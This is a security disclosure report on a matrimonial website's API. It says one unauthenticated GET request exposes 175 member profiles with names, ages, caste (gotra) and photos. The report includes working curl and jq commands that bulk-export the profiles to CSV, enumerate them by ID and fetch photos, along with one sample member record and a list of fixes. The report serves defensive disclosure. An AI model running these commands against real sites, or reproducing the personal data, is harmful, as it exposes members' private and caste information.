# dewanganlink.in — Unauthenticated Data Exposure Report

**Date:** 2026-12-19
**Tested by:** amandewatnitrr (co-owner, authorized)
**Method:** Read-only GET requests, no login, no cookies, no brute forcing

---

## Executive Summary

A single unauthenticated HTTP GET request to the production API returns the full list of all 175 verified member profiles, including names, ages, photos, cities, education, marital status, and gotra — with no login, no session, no API key required.

**This is not a theoretical risk.** The CSV attached to this report was generated from one curl command run from outside the network with zero credentials.

---

## Reproduction Commands

### Method 1: One-shot bulk export (the real problem)

```bash
# This single command returns ALL 175 verified profiles — no auth, no loop, no guessing
curl -s "https://dewanganlink.in/matro/admin/plug/api/?api=ver_pproved_list" | jq '.'
```

### Method 2: Individual profile by ID (documented in VULN-2026-003)

```bash
# Sequential IDs — some 404, others return data
curl -s "https://dewanganlink.in/matro/admin/plug/api/?api=get_profile&ProfileID=14"
```

### Method 3: Export to CSV for review

```bash
# Pull and convert to CSV in one pipeline
curl -s "https://dewanganlink.in/matro/admin/plug/api/?api=ver_pproved_list" \
  | jq -r '.data[] | [.ProfileID, .UserID, .firstname, .GenderName, .Age, .MaritalStatus, .GotraName, .CityName, .ContactCity, .LocationCityName, .EducationDegree, (.ProfileImageURL // "NONE")] | @csv' \
  > exposed_profiles.csv
```

### Method 4: Verify photos are directly accessible (no auth on storage)

```bash
# Pick any ProfileImageURL from the CSV and fetch it — no cookie/token needed
curl -sI "https://dewanganlink.in/matro/admin/plug/uploads/profile_photos/profile_14_1780223796.jpg"
# Returns: HTTP/2 200, Access-Control-Allow-Origin: *, Cache-Control: public
```

---

## What Is Exposed Per Profile

| Field | Example | Risk |
|-------|---------|------|
| ProfileID | 14 | Sequential, enumerable |
| UserID | DL2010 | Internal identifier |
| firstname | Prachi | PII — real name |
| GenderName | Female | Demographic |
| Age | 28 | PII |
| MaritalStatus | Unmarried | Sensitive personal |
| GotraName | गोषा / गोखा | Caste/community — highly sensitive in Indian context |
| CityName / ContactCity | Bilaspur / Raipur | Location PII |
| EducationDegree | B.Sc | PII |
| ProfileImageURL | (direct URL) | Real photo, no auth, publicly cached, CORS: * |

**NOT exposed:** phone, email, mobile, WhatsApp — contacts remain gated behind connection request (confirmed by probing all 21 API endpoints).

---

## Scale of Exposure

- **175 profiles** returned in one request
- **174 with direct photo URLs** (1 without)
- **88 male, 87 female** members
- **~25+ cities** across Chhattisgarh and beyond
- Photos served with `Access-Control-Allow-Origin: *` and `Cache-Control: public, max-age=604800` — meaning CDN/proxies can cache them for a week

---

## What Needs Fixing

### Priority 1: `ver_pproved_list` endpoint
This should NEVER return full profile data to unauthenticated users. Options:
- Require authentication (return 401 for guests)
- Return only ProfileID + first name + city (minimal browse card) for guests
- Paginate and rate-limit even for authenticated users

### Priority 2: `get_profile` guest_preview still returns photo URLs
The guest_preview fix reduced field exposure (good), but still hands out direct, permanent, unauthenticated photo URLs. Photos should be:
- Served through a proxy that checks auth
- Or use signed/expiring URLs
- Or at minimum, return a thumbnail/blurred version for guests

### Priority 3: Photo storage (`/uploads/profile_photos/`)
- Currently: `Access-Control-Allow-Origin: *`, `Cache-Control: public`
- Should be: auth-gated or signed URLs, `Cache-Control: private`
- Directory listing should be disabled (not tested, but worth checking)

### For each affected user (internal action)
Use the attached CSV's `UserID` column to join against your users table. That gives you the contact details needed to:
1. Notify affected members if required
2. Audit which profiles had photos cached by CDN
3. Verify the fix covers all 175

---

## Files In This Export

- `EXPOSURE-REPORT.md` — this file
- `ver_pproved_list_raw.json` — raw API response (175 profiles, as returned by the endpoint)
- `exposed_profiles.csv` — structured extract: ProfileID, UserID, name, gender, age, marital status, gotra, cities, education, photo URL

---

## Note on Contact Details

**Phone/email/mobile are NOT exposed** through any unauthenticated endpoint. All 21 API endpoints in the JS bundle were probed:
- `profile_checker`, `my_request` → return 401 (auth required) ✓
- `get_profile`, `ver_pproved_list` → return profile data but no contact fields ✓
- `list_community`, `list_couple_stories`, `banner_list`, `testimonial_*`, `get_master` → public content, no PII ✓
- `get_next_user` → returns only next UserID string ✓
- Write endpoints (`create_profile`, `update_profile`, `send_request`, `admin_login`, etc.) → not tested (would require writes)

The CSV's `UserID` column is the key to join against your internal DB to find each member's real contact info for notification purposes.
